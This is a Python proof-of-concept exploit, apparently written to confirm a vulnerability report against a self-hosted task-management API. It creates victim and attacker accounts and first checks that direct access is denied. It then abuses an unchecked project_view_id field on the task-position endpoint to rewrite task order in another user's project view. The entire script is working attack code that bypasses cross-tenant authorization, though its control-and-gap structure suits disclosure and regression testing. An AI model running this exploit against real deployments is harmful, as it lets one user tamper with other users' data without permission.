#!/usr/bin/env python3
# Cross-tenant write into another user's project view via the unchecked
# body field `project_view_id` of POST /api/v1/tasks/{task}/position.
import json, sys, time, urllib.request, urllib.error, uuid

if len(sys.argv) != 2:
    print("usage: proof.py http://127.0.0.1:3456"); sys.exit(1)
B = sys.argv[1].rstrip('/') + '/api/v1'

def req(m, p, tok=None, body=None):
    for _ in range(12):
        st, r = _req(m, p, tok, body)
        if st != 429:
            return st, r
        time.sleep(10)
    return st, r

def _req(m, p, tok=None, body=None):
    d = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(B + p, data=d, method=m)
    r.add_header('Content-Type', 'application/json')
    if tok:
        r.add_header('Authorization', 'Bearer ' + tok)
    try:
        with urllib.request.urlopen(r, timeout=30) as f:
            return f.status, json.loads(f.read() or b'null')
    except urllib.error.HTTPError as e:
        t = e.read()
        try:
            return e.code, json.loads(t)
        except Exception:
            return e.code, t

def fail(msg):
    print("FAIL:", msg); print("PROOF: FAILED"); sys.exit(1)

def user(prefix):
    u = prefix + uuid.uuid4().hex[:8]; pw = 'Passw0rd!Passw0rd'
    st, _ = req('POST', '/register', body={'username': u, 'email': u + '@example.com', 'password': pw})
    if st not in (200, 201): fail(f"register {u}: {st}")
    st, r = req('POST', '/login', body={'username': u, 'password': pw})
    if st != 200: fail(f"login {u}: {st}")
    return r['token']

try:
    victim = user('victim'); attacker = user('attacker')

    # Victim's project, its first view, and three tasks
    st, vp = req('PUT', '/projects', victim, {'title': 'victim project'})
    if st not in (200, 201): fail(f"create victim project {st}")
    st, views = req('GET', f"/projects/{vp['id']}/views", victim)
    if st != 200 or not views: fail("list victim views")
    view_id = views[0]['id']
    vtasks = []
    for i in range(3):
        st, t = req('PUT', f"/projects/{vp['id']}/tasks", victim, {'title': f'victim task {i}'})
        if st not in (200, 201): fail(f"create victim task {st}")
        vtasks.append(t['id'])

    def positions():
        st, tl = req('GET', f"/projects/{vp['id']}/views/{view_id}/tasks", victim)
        if st != 200: fail(f"victim list view tasks {st}")
        return {t['id']: t['position'] for t in tl}

    before = positions()
    print("victim view", view_id, "positions before:", before)
    target = min(before, key=lambda k: before[k])   # first task in the view
    target_pos = before[target]

    # Attacker's own project + task
    st, ap = req('PUT', '/projects', attacker, {'title': 'attacker project'})
    if st not in (200, 201): fail("create attacker project")
    st, at = req('PUT', f"/projects/{ap['id']}/tasks", attacker, {'title': 'attacker task'})
    if st not in (200, 201): fail("create attacker task")
    at = at['id']

    # CONTROL: the attacker has no access to the victim's view / tasks
    st1, _ = req('GET', f"/projects/{vp['id']}/views/{view_id}/tasks", attacker)
    st2, _ = req('POST', f"/tasks/{target}/position", attacker,
                 {'project_view_id': view_id, 'position': 1234})
    print("control: attacker read victim view ->", st1, "; attacker set position of victim task ->", st2)
    if st1 != 403 or st2 != 403: fail("control did not show the permission rule holding")
    if positions() != before: fail("control changed data")

    # GAP: attacker uses their OWN task, but names the victim's view in the body
    st, r = req('POST', f"/tasks/{at}/position", attacker,
                {'project_view_id': view_id, 'position': target_pos})
    print("gap: attacker POST /tasks/%d/position {project_view_id:%d} ->" % (at, view_id), st, r)
    if st != 200 or not isinstance(r, dict) or r.get('project_view_id') != view_id:
        fail("position write into victim view was rejected")

    after = positions()
    print("victim view positions after:", after)
    if after.get(target) == target_pos:
        fail("victim task position unchanged")
    print(f"victim task {target} position in victim's view changed by attacker: {target_pos} -> {after[target]}")
    print("PROOF: OK")
    sys.exit(0)
except SystemExit:
    raise
except Exception as e:
    fail(repr(e))
